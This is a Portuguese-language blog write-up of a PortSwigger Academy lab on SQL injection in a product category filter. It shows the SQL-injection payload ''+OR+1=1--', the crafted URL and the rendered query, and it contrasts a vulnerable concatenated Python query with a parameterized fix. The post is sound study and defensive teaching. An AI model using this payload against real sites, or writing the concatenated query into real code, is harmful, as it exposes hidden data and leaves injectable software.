---
layout: post
title: "SQL Injection numa cláusula WHERE (PortSwigger, Apprentice)"
date: 2026-12-09
tags: [web, sqli, sql-injection, portswigger, appsec, defesa]
excerpt: "Primeiro lab de web: um filtro de categoria concatena a entrada do usuário direto no SQL. Com '+OR+1=1-- os produtos ocultos aparecem — e a correção (prepared statement) é de uma linha."
---

## O alvo

Lab **"SQL injection vulnerability in WHERE clause allowing retrieval of hidden data"**
(nível *Apprentice*) da PortSwigger Web Security Academy. É uma loja fictícia com filtros
de categoria. O enunciado já entrega o backend:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

O `AND released = 1` esconde produtos **não lançados**. Objetivo: fazer eles aparecerem.

## A superfície de ataque

Clicar numa categoria gera:

```
GET /filter?category=Accessories
```

E o servidor monta a query concatenando o parâmetro **direto na string SQL**:

```sql
SELECT * FROM products WHERE category = 'Accessories' AND released = 1
```

Aí está o furo: minha entrada vira **parte do código SQL**, não só um dado.

## O payload

```
'+OR+1=1--
```

(no URL, `+` = espaço). A query renderizada fica:

```sql
SELECT * FROM products WHERE category = '' OR 1=1 --' AND released = 1
```

- `'` **fecha** a string da categoria (saio do contexto de dado);
- `OR 1=1` torna o `WHERE` **sempre verdadeiro** → casa todas as linhas;
- `--` **comenta** o resto (`' AND released = 1`), matando o filtro de lançamento.

URL final:

```
/filter?category='+OR+1=1--
```

Resultado: a loja passa a listar **todos** os produtos, incluindo os não lançados.
Banner: *"Congratulations, you solved the lab!"* ✅

## A correção (o lado de quem constrói software)

A vuln existe porque a query foi **concatenada**. A defesa é não deixar dado virar
código — **prepared statement / query parametrizada**:

```python
# vulnerável
cur.execute("SELECT * FROM products WHERE category = '" + cat + "' AND released = 1")

# correto — o valor vai como PARÂMETRO, nunca interpretado como SQL
cur.execute("SELECT * FROM products WHERE category = %s AND released = 1", (cat,))
```

O driver envia a query e os parâmetros em canais separados; `'+OR+1=1--` chega como
uma **string literal de categoria** inofensiva. Validação de entrada ajuda em defesa em
profundidade, mas a trava de verdade é a parametrização.

## Takeaway

SQLi clássico é um **erro de contexto**: dado do usuário cruzando pro contexto de código.
Toda defesa séria mantém os dois canais separados. Entender o ataque **e** a correção é o
que vale num portfólio — quem constrói software precisa dos dois lados.

*Lab resolvido como estudo em ambiente de treino (instância efêmera da PortSwigger).*
